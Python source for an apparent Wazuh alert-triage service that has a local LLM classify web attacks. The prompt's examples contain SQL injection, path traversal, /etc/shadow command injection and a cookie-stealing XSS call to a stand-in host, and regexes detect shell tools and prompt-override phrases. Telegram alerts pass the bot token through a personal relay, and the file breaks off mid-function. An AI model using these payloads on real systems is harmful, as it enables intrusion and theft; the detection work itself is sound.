#!/usr/bin/env python3
"""
ai_triage_engine.py - real-time AI triage of Wazuh alerts (false-positive reduction).

Tails /var/ossec/logs/alerts/alerts.json, enriches each alert (source IP reputation,
endpoint criticality, payload class, recent activity) and asks a local LLM for
  verdict (TRUE_POSITIVE / FALSE_POSITIVE), damage score 1-10, one-line impact summary.

Routing:
  TRUE_POSITIVE and score >= VERIFY_MIN_SCORE (8) -> /var/log/ai_verified_attacks.log
        (Wazuh rule 100500, level 15) + Telegram notification
  score 7 (TRUE_POSITIVE)                          -> archive, route "review"
  everything else                                  -> archive only (analysts are not flooded)

Stdlib only. Run as service user 'aitriage'.
  --selfcheck   ask the LLM about 2 built-in sample alerts (no logs, no Telegram)
  --replay N    classify the last N in-scope alerts from alerts.json (read-only)
  --from-start  on first start read alerts.json from the beginning
"""
import argparse
import html
import json
import logging
import os
import re
import signal
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
import subprocess
import threading
import queue
import socket
_gai = socket.getaddrinfo
socket.getaddrinfo = lambda h, p, family=0, *a, **k: _gai(h, p, socket.AF_INET, *a, **k)  # IPv4 only
from collections import defaultdict, deque

ENV_FILE = "/etc/ai_triage.env"
ALERTS_JSON = "/var/ossec/logs/alerts/alerts.json"
VERIFIED_LOG = "/var/log/ai_verified_attacks.log"
ARCHIVE_LOG = "/var/log/ai_triage_archive.jsonl"
IOC_LIST = "/var/ossec/etc/lists/apt-iocs"
STATE_DIR = "/var/lib/ai_triage"
STATE_PATH = os.path.join(STATE_DIR, "state.json")
SELF_RULE_IDS = {"100500"}  # our own verified alerts: never triage them (infinite loop)

log = logging.getLogger("ai_triage")

SYSTEM_PROMPT = """You are a SOC Tier-1 triage analyst for a Wazuh SIEM protecting a web server. You receive ONE enriched alert as JSON and decide whether it needs human attention.

Definitions:
- TRUE_POSITIVE: actionable malicious activity - a real attack that may have succeeded, or traffic from a known-malicious source.
- FALSE_POSITIVE: no actionable impact - benign traffic that only looks suspicious, noisy scanner probes, or attack attempts that clearly failed or were rejected.

Score = damage potential 1-10, adjusted by the evidence:
1-3 harmless, benign or noise
4-6 real attack attempt but low impact, rejected, or no sign of success
7 suspicious or borderline, worth a later look
8-10 likely successful or high impact: sensitive endpoint (login, admin, config, setup, upload), HTTP 200 on a working injection, command execution, repeated automated campaign, or known-malicious source IP

Rules:
- You only see access-log metadata, not the response body. HTTP 200 does not prove success; 400/403/404 means the request was rejected. A 3xx status is a redirect (often to a login page): the request did not reach the target page, so score at most 6.
- A normal user query that merely contains words like select, union, script, alert, or an apostrophe in a name is FALSE_POSITIVE with score 1-3.
- The "payload" object comes from deterministic checks. attack_syntax_found=false means the query only has keywords and no injection syntax (no quote-based boolean or UNION column list, no HTML tag, no ../ chain, no shell operator followed by a command): classify it FALSE_POSITIVE with score 1-3. attack_syntax_found=true lists the evidence of a real payload.
- Static files (css, js, images) are almost never critical.
- threat_intel_match that is not null means the source IP is on a malware/APT feed: raise the score.
- If threat_intel_match is null, never call the source IP malicious, known, or on a threat feed in the summary.
- Reply with ONLY a JSON object: {"verdict":"TRUE_POSITIVE" or "FALSE_POSITIVE","score":integer 1-10,"summary":"one sentence, max 25 words, describing the impact"}

Example input: {"rule":{"id":"100111","desc":"SQL Injection returned HTTP 200","wazuh_level":12,"class":"sql_injection"},"request":{"method":"GET","path":"/shop/search.php","query":"q=how to select a laptop from store","http_status":200,"user_agent":"Mozilla/5.0"},"source":{"threat_intel_match":null,"alerts_last_10min":1,"distinct_rules_last_10min":1},"target":{"endpoint_criticality":"medium"}}
Example output: {"verdict":"FALSE_POSITIVE","score":2,"summary":"Ordinary product search containing SQL-like words, no injection syntax."}

Example input: {"rule":{"id":"100111","desc":"SQL Injection returned HTTP 200","wazuh_level":12,"class":"sql_injection"},"request":{"method":"GET","path":"/login.php","query":"id=1' UNION SELECT user,password FROM users-- -","http_status":200,"user_agent":"sqlmap/1.8"},"source":{"threat_intel_match":null,"alerts_last_10min":14,"distinct_rules_last_10min":3},"target":{"endpoint_criticality":"high"}}
Example output: {"verdict":"TRUE_POSITIVE","score":9,"summary":"Active UNION-based SQL injection on the login page may expose stored credentials."}

Example input: {"rule":{"id":"100130","desc":"Path Traversal / LFI attempt","wazuh_level":10,"class":"path_traversal_lfi"},"request":{"method":"GET","path":"/cgi-bin/view.php","query":"f=../../etc/passwd","http_status":404,"user_agent":"Nikto"},"source":{"threat_intel_match":null,"alerts_last_10min":40,"distinct_rules_last_10min":4},"target":{"endpoint_criticality":"medium"}}
Example output: {"verdict":"FALSE_POSITIVE","score":3,"summary":"Directory traversal probe rejected with 404, no data exposed."}

Example input: {"rule":{"id":"100111","desc":"SQL Injection returned HTTP 200","wazuh_level":12,"class":"sql_injection"},"request":{"method":"GET","path":"/blog/search.php","query":"q=difference between inner join and union in databases","http_status":200,"user_agent":"Mozilla/5.0"},"source":{"threat_intel_match":null,"alerts_last_10min":1,"distinct_rules_last_10min":1},"target":{"endpoint_criticality":"medium"},"payload":{"attack_syntax_found":false,"evidence":[]}}
Example output: {"verdict":"FALSE_POSITIVE","score":2,"summary":"Database-topic search with SQL words only, no injection syntax."}

Example input: {"rule":{"id":"100120","desc":"Cross-Site Scripting attempt","wazuh_level":10,"class":"xss"},"request":{"method":"GET","path":"/help/search.php","query":"q=explain window.alert and prompt methods in js","http_status":200,"user_agent":"Mozilla/5.0"},"source":{"threat_intel_match":null,"alerts_last_10min":1,"distinct_rules_last_10min":1},"target":{"endpoint_criticality":"medium"},"payload":{"attack_syntax_found":false,"evidence":[]}}
Example output: {"verdict":"FALSE_POSITIVE","score":2,"summary":"JavaScript-topic search with keywords only, no markup or payload."}

Example input: {"rule":{"id":"100120","desc":"Cross-Site Scripting attempt","wazuh_level":10,"class":"xss"},"request":{"method":"GET","path":"/profile/view.php","query":"name=<script>fetch(//x.example/c?d=+document.cookie)</script>","http_status":200,"user_agent":"Mozilla/5.0"},"source":{"threat_intel_match":null,"alerts_last_10min":3,"distinct_rules_last_10min":2},"target":{"endpoint_criticality":"high"},"payload":{"attack_syntax_found":true,"evidence":["xss_tag"]}}
Example output: {"verdict":"TRUE_POSITIVE","score":9,"summary":"Script tag payload that sends cookies to an external host."}

Example input: {"rule":{"id":"100140","desc":"OS Command Injection attempt","wazuh_level":12,"class":"command_injection"},"request":{"method":"GET","path":"/tools/ping.php","query":"ip=127.0.0.1; cat /etc/shadow","http_status":200,"user_agent":"curl/8.5.0"},"source":{"threat_intel_match":null,"alerts_last_10min":2,"distinct_rules_last_10min":2},"target":{"endpoint_criticality":"high"},"payload":{"attack_syntax_found":true,"evidence":["shell_operator_command"]}}
Example output: {"verdict":"TRUE_POSITIVE","score":9,"summary":"Shell command appended to a ping parameter, likely command execution."}"""

RESPONSE_SCHEMA = {
    "type": "object",
    "properties": {
        "verdict": {"type": "string", "enum": ["TRUE_POSITIVE", "FALSE_POSITIVE"]},
        "score": {"type": "integer", "minimum": 1, "maximum": 10},
        "summary": {"type": "string"},
    },
    "required": ["verdict", "score", "summary"],
}

CLASSES = [  # (wazuh group, label, base score) - first match wins
    ("ioc_match", "threat_intel_match", 9),
    ("command_injection", "command_injection", 7),
    ("automated_attack", "automated_attack_campaign", 7),
    ("sql_injection", "sql_injection", 6),
    ("rfi", "remote_file_inclusion", 6),
    ("lfi", "path_traversal_lfi", 5),
    ("path_traversal", "path_traversal_lfi", 5),
    ("xss", "xss", 4),
    ("sensitive_path", "sensitive_path_probe", 3),
    ("web_scanner", "scanner_fingerprint", 2),
]
CRIT_HIGH = re.compile(
    r"(?i)/(?:admin\w*|login\w*|logout|signin|setup|install|config\w*|phpmyadmin|pma|"
    r"wp-admin|wp-login\.php|manager|console|api|upload\w*|vulnerabilities|backup\w*|\.env|\.git)(?:[/.?]|$)"
)
STATIC = re.compile(r"(?i)\.(?:css|js|map|png|jpe?g|gif|svg|ico|webp|woff2?|ttf|eot)$")
INJECTION = re.compile(r"(?i)ignore (?:all |any |the )?(?:previous|above|prior)|system prompt|false_positive|true_positive|verdict")


# ------------------------------------------------------------------ helpers
def load_env():
    if not os.path.exists(ENV_FILE):
        return
    try:
        with open(ENV_FILE) as fh:
            for line in fh:
                line = line.strip()
                if line and not line.startswith("#") and "=" in line:
                    k, v = line.split("=", 1)
                    os.environ.setdefault(k.strip(), v.strip().strip('"').strip("'"))
    except OSError as exc:
        log.warning("cannot read %s: %s", ENV_FILE, exc)


class Config:
    def __init__(self):
        e = os.environ.get
        self.llm_url = e("LLM_URL", "http://127.0.0.1:8080/v1/chat/completions")
        self.llm_timeout = int(e("LLM_TIMEOUT", "180"))
        self.min_level = int(e("TRIAGE_MIN_LEVEL", "6"))
        self.verify_min_score = int(e("VERIFY_MIN_SCORE", "8"))
        self.dedup_window = int(e("DEDUP_WINDOW", "600"))
        self.fast_drop = e("FAST_DROP_FAILED", "true").lower() == "true"
        self.fast_drop_status = {
            int(x) for x in e("FAST_DROP_STATUS", "400,401,403,404,405,410,414").split(",") if x.strip()
        }
        self.tg_token = e("TELEGRAM_BOT_TOKEN", "")
        self.tg_chat = e("TELEGRAM_CHAT_ID", "")
        self.startup_notice = e("STARTUP_NOTICE", "true").lower() == "true"
        self.shadow = e("SHADOW_MODE", "false").lower() == "true"


def http_post_json(url, payload, timeout):
    req = urllib.request.Request(
        url, data=json.dumps(payload).encode("utf-8"), method="POST",
        headers={"Content-Type": "application/json"},
    )
    with urllib.request.urlopen(req, timeout=timeout) as resp:
        return json.loads(resp.read().decode("utf-8"))


def append_line(path, obj):
    with open(path, "a", encoding="utf-8") as fh:
        fh.write(json.dumps(obj, ensure_ascii=False, separators=(",", ":")) + "\n")


def _telegram_send_sync(cfg, text):
    if not (cfg.tg_token and cfg.tg_chat):
        log.warning("telegram not configured, notification skipped")
        return False
    payload = json.dumps({"chat_id": cfg.tg_chat, "text": text, "parse_mode": "HTML",
                          "disable_web_page_preview": True})
    q = lambda v: v.replace("\\", "\\\\").replace('"', '\\"')
    conf = 'url = "%s"\nheader = "Content-Type: application/json"\ndata = "%s"\n' % (
        q("https://tg-relay.sulemansaqib34917.workers.dev/bot%s/sendMessage" % cfg.tg_token), q(payload))
    for _ in range(3):
        try:
            r = subprocess.run(["curl", "-4", "-sS", "-m", "20", "--connect-timeout", "6", "-K", "-", "-o", "/dev/null",
                                "-w", "%{http_code}"], input=conf, capture_output=True,
                               text=True, timeout=30)
            if r.stdout.strip() == "200":
                return True
            log.error("telegram HTTP %s", r.stdout.strip() or "no-response")
        except Exception as exc:  # never log exception text: it can contain the token
            log.error("telegram error: %s", exc.__class__.__name__)
    return False


_TGQ = queue.PriorityQueue(maxsize=200)


def _tg_worker():
    while True:
        priority, sequence, cfg, text = _TGQ.get()
        try:
            _telegram_send_sync(cfg, text)
        except Exception as exc:
            log.error("telegram worker error: %s", exc.__class__.__name__)
        finally:
            _TGQ.task_done()


threading.Thread(target=_tg_worker, daemon=True).start()


def telegram_send(cfg, text, priority=10):
    """Non-blocking priority queue: lower priority number sends first."""
    try:
        _TGQ.put_nowait((priority, time.monotonic_ns(), cfg, text))
        return True
    except queue.Full:
        log.error("telegram priority queue full, message dropped (priority=%s)", priority)
        return False


def classify(groups, level):
    for grp, label, base in CLASSES:
        if grp in groups:
            return label, base
    return "other", max(1, min(10, level // 2 + 1))


def endpoint_criticality(path):
    if not path:
        return "n/a"
    if CRIT_HIGH.search(path):
        return "high"
    if STATIC.search(path):
        return "low"
    return "medium"


def mk(verdict, score, summary, decided_by):
    return {"verdict": verdict, "score": score, "summary": summary, "decided_by": decided_by}


def parse_llm_json(text):
    m = re.search(r"\{.*\}", text, re.S)
    if not m:
        raise ValueError("no JSON object in LLM reply")
    obj = json.loads(m.group(0))
    verdict = str(obj.get("verdict", "")).strip().upper().replace(" ", "_")
    if verdict not in ("TRUE_POSITIVE", "FALSE_POSITIVE"):
        raise ValueError("invalid verdict %r" % verdict)
    score = max(1, min(10, int(obj.get("score"))))
    summary = re.sub(r"\s+", " ", str(obj.get("summary", ""))).strip()[:200] or "No summary."
    return {"verdict": verdict, "score": score, "summary": summary}


def heuristic_score(ctx):
    """Used only when the LLM is unreachable, so real attacks are never silently lost."""
    score = ctx["base"]
    st = int(ctx["status"]) if ctx["status"] else 0
    if 200 <= st < 300:
        score += 2
    elif 300 <= st < 400:
        score -= 2
    elif st >= 500:
        score += 1
    elif st >= 400:
        score -= 4
    if ctx["crit"] == "high":
        score += 1
    if ctx["ioc"]:
        score += 2
    if ctx["alerts_10m"] >= 8:
        score += 1
    return max(1, min(10, score))


class IocList:
    """Reads the CDB list written by ioc_harvester.py (key:value lines)."""

    def __init__(self, path):
        self.path, self.mtime, self.data = path, 0, {}

    def lookup(self, key):
        try:
            m = os.stat(self.path).st_mtime
            if m != self.mtime:
                data = {}
                with open(self.path) as fh:
                    for line in fh:
                        k, _, v = line.rstrip("\n").partition(":")
                        if k:
                            data[k.lower()] = v
                self.data, self.mtime = data, m
        except OSError:
            pass
        return self.data.get(key.lower())


class Tailer:
    """Follows alerts.json across rotation/truncation and resumes after restarts."""

    def __init__(self, path, saved, from_start):
        self.path = path
        while True:
            try:
                self.fh = open(path, "rb")
                break
            except FileNotFoundError:
                time.sleep(2)
        st = os.fstat(self.fh.fileno())
        self.inode = st.st_ino
        if saved and saved.get("inode") == st.st_ino and 0 <= saved.get("offset", 0) <= st.st_size:
            self.offset = saved["offset"]
            log.info("resuming alerts.json at offset %d", self.offset)
        elif saved or from_start:
            self.offset = 0
            log.info("reading alerts.json from the beginning")
        else:
            self.offset = st.st_size
            log.info("first start: skipping %d bytes of existing alerts", st.st_size)
        self.fh.seek(self.offset)

    def poll(self):
        line = self.fh.readline()
        if line.endswith(b"\n"):
            self.offset += len(line)
            return line.decode("utf-8", "replace")
        if line:  # incomplete line: wait for the rest
            self.fh.seek(self.offset)
        try:
            st = os.stat(self.path)
        except FileNotFoundError:
            return None
        if st.st_ino != self.inode:
            log.info("alerts.json rotated, reopening")
            self.fh.close()
            self.fh = open(self.path, "rb")
            self.inode = os.fstat(self.fh.fileno()).st_ino
            self.offset = 0
        elif st.st_size < self.offset:
            log.info("alerts.json truncated, rewinding")
            self.fh.seek(0)
            self.offset = 0
        return None

    def backlog_kb(self):
        try:
            return max(0, os.fstat(self.fh.fileno()).st_size - self.offset) // 1024
        except OSError:
            return -1


# ------------------------------------------------------------------- engine
import hashlib

INJECTION_STRICT = re.compile(
    r"ignore\s+(all\s+|any\s+)?(the\s+)?(previous|prior|above|earlier)\s+(instructions?|prompts?|rules)"
    r"|disregard\s+(all\s+|the\s+)?(previous|prior|above)"
    r"|system\s+prompt|you\s+are\s+now\s+an?\b"
    r"|(classify|mark|treat|label)\s+(this|it)\b.{0,30}(false.?positive|benign|safe)"
    r"|(respond|reply|answer|output)\s+(only\s+)?with\b.{0,30}(false.?positive|benign)"
    r"|[\"']verdict[\"']\s*:", re.I)

OVERCLAIM = re.compile(r"expos|success|succeed|compromis|exfiltrat|leaked|stolen|executed|gained access|bypassed", re.I)
THREAT_CLAIM = re.compile(r"known[- ]malicious|malicious\s+(?:ip|source|actor|host|address)|threat[- ]?intel|\bapt\b|botnet|blocklist|blacklist|bad reputation", re.I)
RATE_N = int(os.environ.get("VERIFIED_RATE_N", "3"))              # max verified alerts per source IP ...
RATE_WINDOW = int(os.environ.get("VERIFIED_RATE_WINDOW", "600"))  # ... per this many seconds
LLM_BUDGET_N = int(os.environ.get("LLM_BUDGET_N", "8"))           # LLM calls per source IP per 10 min


# ---- deterministic attack-syntax evidence (hybrid rule + AI) ----------------
SYNTAX_CLASSES = {"sql_injection", "xss", "path_traversal_lfi", "remote_file_inclusion",
                  "command_injection", "automated_attack_campaign"}
_PV = r"(?:^|&)[\w.\[\]\-]*=\s*"   # start of a parameter value in the decoded query string
SYNTAX_PATTERNS = [
    ("sql_quote_boolean", re.compile(r"['\"`]\s*\)?\s*(?:or|and|union|order\s+by|group\s+by|having|select|;|--|#|/\*)", re.I)),
    ("sql_numeric_tautology", re.compile(_PV + r"-?\d+\s*\)?\s+(?:or|and)\s+\(?\d+\s*(?:=|<|>|like)", re.I)),
    ("sql_numeric_union", re.compile(_PV + r"-?\d+\s*\)?\s+union\s+(?:all\s+)?select\b", re.I)),
    ("sql_union_columns", re.compile(r"\bunion\s+(?:all\s+)?select\s+(?:null|\d+|[\w.()]+)\s*(?:,|--|#|/\*)", re.I)),
    ("sql_time_based", re.compile(r"(?:\band\b|\bor\b|\bxor\b|;|['\"]|\|\||&&)\s*\(?\s*(?:select\s+)?\(?\s*(?:sleep|benchmark|pg_sleep)\s*\(", re.I)),
    ("sql_schema_or_file", re.compile(r"information_schema|load_file\s*\(|into\s+(?:out|dump)file", re.I)),
    ("xss_tag", re.compile(r"</?(?:script|img|svg|iframe|body|input|details|marquee|object|embed|a|div|style|link|meta|video|audio)\b", re.I)),
    ("xss_js_uri", re.compile(r"javascript:\s*(?:alert|prompt|confirm|eval|document|window|fetch|location)", re.I)),
    ("xss_handler_call", re.compile(r"\bon[a-z]{3,15}\s*=\s*['\"]?\s*[\w.]+\s*\(", re.I)),
    ("path_traversal", re.compile(r"(?:\.\.[/\\]){2,}|\.\.[/\\]+(?:etc|proc|windows|boot|var|root|home|usr)\b|\x00|php://(?:filter|input)|(?:file|data|expect|zip|phar)://", re.I)),
    ("sensitive_file_value", re.compile(_PV + r"(?:/etc/(?:passwd|shadow|hosts)|[a-z]:\\windows|/proc/self)", re.I)),
    ("remote_url_value", re.compile(_PV + r"(?:https?|ftp)://", re.I)),
    ("shell_operator_command", re.compile(r"(?:;|\|\||\||&&|`|\$\()\s*(?:cat|ls|id|whoami|uname|pwd|wget|curl|nc|ncat|bash|sh|ping|nslookup|powershell|cmd|python3?|perl|chmod|rm|echo)\b", re.I)),
]
ATTACK_TOOL_UA = re.compile(r"sqlmap|nikto|nmap|acunetix|wpscan|nessus|zgrab|nuclei|gobuster|dirbuster|feroxbuster|masscan|havij", re.I)


def attack_syntax(ctx):
    """Evidence that the request carries real attack syntax, not just keywords."""
    q = str(ctx.get("query") or "")
    found = [name for name, rx in SYNTAX_PATTERNS if rx.search(q)]
    if re.search(r"(?:\.\.[/\\])", str(ctx.get("path") or "")):
        found.append("path_traversal_in_path")
    if ATTACK_TOOL_UA.search(str(ctx.get("ua") or "")):
        found.append("attack_tool_ua")
    return found


class Engine:
    def __init__(self, cfg, args):
        self.cfg, self.args = cfg, args
        self.ioc = IocList(IOC_LIST)
        self.recent = defaultdict(deque)   # ip -> deque[(ts, rule_id)]
        self.cache = {}                    # key -> {"res","ts","count"}
        self.stats = defaultdict(int)
        self.use_schema = True
        self.stop = False
        self.tail = None

    # --- enrichment -------------------------------------------------------
    def note(self, ip, rule_id, now):
        dq = self.recent[ip]
        dq.append((now, rule_id))
        while dq and now - dq[0][0] > 600:
            dq.popleft()

    def build_context(self, alert):
        now = time.time()
        rule = alert.get("rule") or {}
        rid = str(rule.get("id", ""))
        try:
            level = int(rule.get("level", 0))
        except (TypeError, ValueError):
            level = 0
        data = alert.get("data") or {}
        srcip = str(data.get("srcip") or "")
        if srcip:
            self.note(srcip, rid, now)
        # FW_BURST_NOTIFY: pfSense burst (rule 100701) -> direct Telegram, no LLM, once per source per 10 min
        if rid == "100701":
            seen = getattr(self, "_fw_seen", None)
            if seen is None:
                seen = self._fw_seen = {}
            if now - seen.get(srcip, 0) > 600:
                seen[srcip] = now
                telegram_send(self.cfg, (
                    "<b>FIREWALL BURST</b> (pfSense, level %d)\n"
                    "<b>Source:</b> %s\n"
                    "<b>Wazuh rule:</b> 100701 %s\n"
                    "<b>Path:</b> direct rule alert (no LLM)"
                ) % (level, html.escape(srcip), html.escape(str(rule.get("description", ""))[:100])), priority=1)
            return None
        if rid in SELF_RULE_IDS or level < self.cfg.min_level:
            return None
        if not str(data.get("url") or ""):
            return None  # web-only: non-web alerts stay in normal Wazuh flow
        groups = list(rule.get("groups") or [])
        url = str(data.get("url") or "")
        sid = str(data.get("id") or "")
        status = sid if (url and re.fullmatch(r"\d{3}", sid)) else ""
        method = str(data.get("protocol") or "") if url else ""
        parts = urllib.parse.urlsplit(url) if url else None
        path = parts.path if parts else ""
        query = urllib.parse.unquote_plus(parts.query)[:300] if parts else ""
        full_log = str(alert.get("full_log") or "")
        m = re.search(r'"([^"]*)"\s*$', full_log)
        ua = m.group(1)[:120] if (m and url) else ""
        payload_class, base = classify(groups, level)
        dq = self.recent.get(srcip) or ()
        return {
            "alert_id": str(alert.get("id", "")), "timestamp": str(alert.get("timestamp", "")),
            "rule_id": rid, "level": level, "rule_desc": str(rule.get("description", "")),
            "groups": groups, "srcip": srcip, "method": method, "path": path, "query": query,
            "url": url, "status": status, "ua": ua, "payload_class": payload_class, "base": base,
            "crit": endpoint_criticality(path), "ioc": self.ioc.lookup(srcip) if srcip else None,
            "alerts_10m": len(dq), "distinct_10m": len({r for _, r in dq}),
            "log_excerpt": "" if url else ((str((alert.get("syscheck") or {}).get("path") or "") + " " + full_log)[:300]),
        }

    @staticmethod
    def llm_view(ctx):
        view = {
            "rule": {"id": ctx["rule_id"], "desc": ctx["rule_desc"][:150],
                     "wazuh_level": ctx["level"], "class": ctx["payload_class"]},
            "request": {"method": ctx["method"], "path": ctx["path"][:200], "query": ctx["query"],
                        "http_status": int(ctx["status"]) if ctx["status"] else None,
                        "user_agent": ctx["ua"]},
            "source": {"threat_intel_match": ctx["ioc"], "alerts_last_10min": ctx["alerts_10m"],
                       "distinct_rules_last_10min": ctx["distinct_10m"]},
            "target": {"endpoint_criticality": ctx["crit"]},
        }
        ev = attack_syntax(ctx)
        view["payload"] = {"attack_syntax_found": bool(ev), "evidence": ev[:4]}
        if ctx["log_excerpt"]:
            view["log_excerpt"] = ctx["log_excerpt"]
        return view

    # --- decision ---------------------------------------------------------
    def ask_llm(self, ctx):
        body = {
            "model": "local",
            "messages": [
                {"role": "system", "content": SYSTEM_PROMPT},
                {"role": "user", "content": json.dumps(self.llm_view(ctx), ensure_ascii=False,
                                                       separators=(",", ":"))},
            ],
            "temperature": 0,
            "max_tokens": 70,
        }
        if self.use_schema:
            body["response_format"] = {"type": "json_object", "schema": RESPONSE_SCHEMA}
        try:
            out = http_post_json(self.cfg.llm_url, body, self.cfg.llm_timeout)
        except urllib.error.HTTPError as exc:
            if exc.code in (400, 422) and self.use_schema:
                log.warning("LLM server rejected the JSON schema, retrying without it")
                self.use_schema = False
                return self.ask_llm(ctx)
            raise
        return parse_llm_json(out["choices"][0]["message"]["content"])

    @staticmethod
    def guardrails(ctx, res):
        ev = attack_syntax(ctx)
        if (res["verdict"] == "TRUE_POSITIVE" and not ev and not ctx["ioc"]
                and ctx["payload_class"] in SYNTAX_CLASSES):
            cls = ctx["payload_class"].replace("_", " ")
            note = res.get("summary", "")
            if ctx["crit"] == "high":
                res["score"] = min(res["score"], 7)
                res["summary"] = "%s keywords without attack syntax on a sensitive endpoint; needs review." % cls
                res["decided_by"] = "llm+syntax_guardrail"
                res["llm_note"] = note
                return res
            out = mk("FALSE_POSITIVE", 3, "Query contains %s keywords but no attack syntax (words only); treated as benign." % cls,
                     "llm+syntax_guardrail")
            out["llm_note"] = note
            return out
        if ctx["ioc"] and res["verdict"] == "TRUE_POSITIVE":
            res["score"] = max(res["score"], 8)
        st3 = int(ctx["status"]) if ctx["status"] else 0
        if res["verdict"] == "TRUE_POSITIVE" and 300 <= st3 < 400 and not ctx["ioc"]:
            res["score"] = min(res["score"], 7)
            res["summary"] = "%s attempt on %s redirected (HTTP %d); request likely did not reach the target page." % (
                ctx["payload_class"].replace("_", " "), ctx["path"][:80], st3)
        if res["verdict"] == "FALSE_POSITIVE":
            st = int(ctx["status"]) if ctx["status"] else 0
            if ctx["crit"] == "high" and 200 <= st < 300 and ctx["payload_class"] != "other":
                return mk("TRUE_POSITIVE", 7, "Guardrail: LLM said benign but a sensitive endpoint returned HTTP %d; needs review." % st, "guardrail")
            res["score"] = min(res["score"], 4)
        return res

    def decide(self, ctx):
        cfg = self.cfg
        status = int(ctx["status"]) if ctx["status"] else 0
        if "ioc_match" in ctx["groups"]:
            key = ("ioc", ctx["srcip"], ctx["status"][:1])
            now = time.time()
            hit = self.cache.get(key)
            if hit and now - hit["ts"] < cfg.dedup_window:
                hit["count"] += 1
                self.stats["cache_hit"] += 1
                res = mk("TRUE_POSITIVE", 9, "Repeat traffic from known malicious source.", "cache")
                res["duplicate"] = True
                return res
            self.cache[key] = {"res": mk("TRUE_POSITIVE", 9, "IOC source.", "threat_intel"), "ts": now, "count": 1}
            self.stats["fast_ioc"] += 1
            return mk("TRUE_POSITIVE", 9, "Traffic from known malicious source %s (%s)."
                      % (ctx["srcip"], ctx["ioc"] or "threat-intel list"), "threat_intel")
        if cfg.fast_drop and status in cfg.fast_drop_status:
            self.stats["fast_status"] += 1
            return mk("FALSE_POSITIVE", 2, "%s probe rejected by the server (HTTP %d), no impact."
                      % (ctx["payload_class"].replace("_", " "), status), "fastpath_status")
        if INJECTION_STRICT.search(urllib.parse.unquote_plus(ctx["url"]) + " " + ctx["ua"]):
            self.stats["fast_injection"] += 1
            return mk("TRUE_POSITIVE", 8, "Request contains text aimed at manipulating the AI triage (prompt injection).", "guardrail_injection")
        key = (ctx["rule_id"], ctx["srcip"], ctx["status"], ctx["method"],
               hashlib.sha256((ctx["url"] + "|" + ctx["ua"]).encode("utf-8", "replace")).hexdigest())
        now = time.time()
        hit = self.cache.get(key)
        if hit and now - hit["ts"] < cfg.dedup_window:
            hit["count"] += 1
            self.stats["cache_hit"] += 1
            res = dict(hit["res"])
            res["decided_by"], res["duplicate"] = "cache", True
            res.pop("llm_ms", None)
            return res
        camp_key = (ctx["rule_id"], ctx["srcip"], ctx["status"], ctx["path"])
        camp = self.__dict__.setdefault("camp", {})
        if not self._llm_budget_ok(ctx["srcip"]):
            prev = camp.get(camp_key)
            if prev and now - prev["ts"] < cfg.dedup_window:
                self.stats["budget_reuse"] += 1
                res = dict(prev["res"])
                res["decided_by"], res["duplicate"] = "campaign_budget", True
                res.pop("llm_ms", None)
                return res

            self.stats["budget_exhausted"] += 1
            score = heuristic_score(ctx)
            if ctx["payload_class"] != "other":
                score = max(score, cfg.verify_min_score - 1)
                verdict = "TRUE_POSITIVE"
            else:
                verdict = "TRUE_POSITIVE" if score >= cfg.verify_min_score else "FALSE_POSITIVE"

            return mk(
                verdict,
                score,
                "LLM budget exhausted: heuristic fallback used; no LLM call made.",
                "budget_fallback"
            )
        try:
            t_llm = time.time()
            res = self.guardrails(ctx, self.ask_llm(ctx))
            res["llm_ms"] = int((time.time() - t_llm) * 1000)
            res.setdefault("decided_by", "llm")
            if res["verdict"] == "TRUE_POSITIVE" and "redirected (HTTP" not in res["summary"] and res.get("decided_by") != "llm+syntax_guardrail":
                # the 3B model sometimes invents facts: alerts carry a fact-based sentence, LLM text is kept as llm_note
                res["llm_note"] = res["summary"]
                res["summary"] = "%s attempt on %s (HTTP %s, %s-criticality endpoint, %d alerts from this source in 10 min); success not confirmed by logs." % (
                    ctx["payload_class"].replace("_", " "), ctx["path"][:80], ctx["status"] or "-", ctx["crit"], ctx["alerts_10m"])
            if THREAT_CLAIM.search(res["summary"]) and not ctx["ioc"]:
                res["summary"] = "%s attempt on %s (HTTP %s); source is not on the threat-intel list." % (
                    ctx["payload_class"].replace("_", " "), ctx["path"][:80], ctx["status"] or "-")
            self.stats["llm_ok"] += 1
            self.cache[key] = {"res": dict(res), "ts": now, "count": 1}
            old_c = camp.get(camp_key)
            if not old_c or now - old_c["ts"] >= cfg.dedup_window or res["score"] >= old_c["res"]["score"]:
                camp[camp_key] = {"res": dict(res), "ts": now}
            return res
        except Exception as exc:
            self.stats["llm_error"] += 1
            log.error("LLM failed (%s: %s), using heuristic fallback", exc.__class__.__name__, exc)
            score = heuristic_score(ctx)
            if ctx["payload_class"] != "other":
                score = max(score, cfg.verify_min_score - 1)  # at least "review"
                verdict = "TRUE_POSITIVE"
            else:
                verdict = "TRUE_POSITIVE" if score >= cfg.verify_min_score else "FALSE_POSITIVE"
            return mk(verdict, score, "LLM unavailable: score from rule class, HTTP status and endpoint criticality.",
                      "heuristic_fallback")

    # --- routing ----------------------------------------------------------
    def finish(self, ctx, res, emit=True):
        if res.get("duplicate"):
            route = "duplicate_suppressed"
        elif res["verdict"] == "TRUE_POSITIVE" and res["score"] >= self.cfg.verify_min_score:
            route = "verified"
        elif res["verdict"] == "TRUE_POSITIVE" and res["score"] == self.cfg.verify_min_score - 1:
            route = "review"
        else:
            route = "dropped"
        if emit and route == "verified":
            if ctx.get("ioc"):
                self.stats["rate_bypass_ioc"] += 1
                ctx["_rate_bypass"] = "ioc_match"
            else:
                ok, sup = self._rate_ok(ctx["srcip"])
                if ok:
                    ctx["_suppressed"] = sup
                else:
                    route = "rate_limited"
        self.stats[route] += 1
        if not emit:
            return route
        if route == "verified" and not self.cfg.shadow:
            self.emit_verified(ctx, res)
        append_line(ARCHIVE_LOG, {
            "ts": time.strftime("%Y-%m-%dT%H:%M:%S%z"), "route": route, "decided_by": res["decided_by"],
            "verdict": res["verdict"], "score": res["score"], "summary": res["summary"],
            "rule_id": ctx["rule_id"], "level": ctx["level"], "src_ip": ctx["srcip"],
            "method": ctx["method"], "url": ctx["url"][:300], "status": ctx["status"],
            "alert_id": ctx["alert_id"], "shadow": self.cfg.shadow, "llm_ms": res.get("llm_ms"), "llm_note": res.get("llm_note"),
        })
        return route

    def _llm_budget_ok(self, ip):
        """Per-IP LLM budget: scanners create hundreds of unique URLs; after LLM_BUDGET_N calls in
        10 minutes, repeats on the same rule/status/path reuse the highest earlier verdict."""
        now = time.time()
        q = self.__dict__.setdefault("_llmq", {}).setdefault(ip, deque())
        while q and now - q[0] > 600:
            q.popleft()
